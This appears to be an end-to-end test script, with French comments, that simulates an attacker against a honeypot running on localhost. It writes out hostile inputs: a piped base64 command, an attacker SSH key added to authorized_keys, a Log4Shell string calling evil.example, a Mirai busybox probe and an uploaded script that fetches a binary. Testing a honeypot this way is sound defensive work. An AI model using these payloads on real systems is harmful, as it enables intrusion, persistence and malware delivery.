"""Test de bout en bout : simule un attaquant contre le honeypot lancé en local.

    python -m honeypot.main            (terminal 1)
    python scripts/smoke_test.py       (terminal 2)
"""
import asyncio
import ftplib
import io
import socket

import aiohttp
import asyncssh

HOST = "127.0.0.1"


async def ssh_attack():
    async with asyncssh.connect(HOST, 2222, username="root", password="root",
                                known_hosts=None) as conn:
        r = await conn.run("uname -a; id; cat /proc/cpuinfo | grep 'model name' | head -n 1")
        print("[ssh exec]", r.stdout.strip().replace("\n", " | "))
        proc = await conn.create_process(term_type="xterm")
        for cmd in ["cd /tmp", "echo bHMgLWxhIC9yb290 | base64 -d | sh",
                    'echo "ssh-rsa AAAAB3NzaSMOKETEST attacker@kali" >> ~/.ssh/authorized_keys',
                    "crontab -l", "history -c", "exit"]:
            proc.stdin.write(cmd + "\n")
        out = await asyncio.wait_for(proc.stdout.read(), 10)
        print("[ssh shell]", len(out), "octets reçus, prompt ok:", "root@srv-prod-01" in out)


async def http_attack():
    async with aiohttp.ClientSession() as s:
        async with s.get(f"http://{HOST}:8080/.env") as r:
            print("[http .env]", r.status, r.headers.get("Server"))
        async with s.post(f"http://{HOST}:8080/wp-login.php", data={"log": "admin", "pwd": "admin123"}) as r:
            print("[http wp-login]", r.status)
        async with s.get(f"http://{HOST}:8080/x", headers={"User-Agent": "${jndi:ldap://evil.example/a}"}) as r:
            print("[http log4shell]", r.status)


def telnet_attack():
    s = socket.create_connection((HOST, 2323), timeout=5)
    for line in [b"root\r\n", b"root\r\n", b"/bin/busybox MIRAI\r\n", b"exit\r\n"]:
        s.recv(4096)
        s.sendall(line)
    data = b""
    try:
        while chunk := s.recv(4096):
            data += chunk
    except socket.timeout:
        pass
    print("[telnet] applet not found:", b"MIRAI: applet not found" in data)


def ftp_attack():
    f = ftplib.FTP()
    f.connect(HOST, 2121, timeout=5)
    f.login("anonymous", "x@x")
    f.storbinary("STOR evil.sh", io.BytesIO(b"#!/bin/sh\nwget http://example.invalid/x86\n"))
    print("[ftp] listing:", f.nlst()[:1])
    f.quit()


async def main():
    await ssh_attack()
    await http_attack()
    await asyncio.to_thread(telnet_attack)
    await asyncio.to_thread(ftp_attack)


if __name__ == "__main__":
    asyncio.run(main())
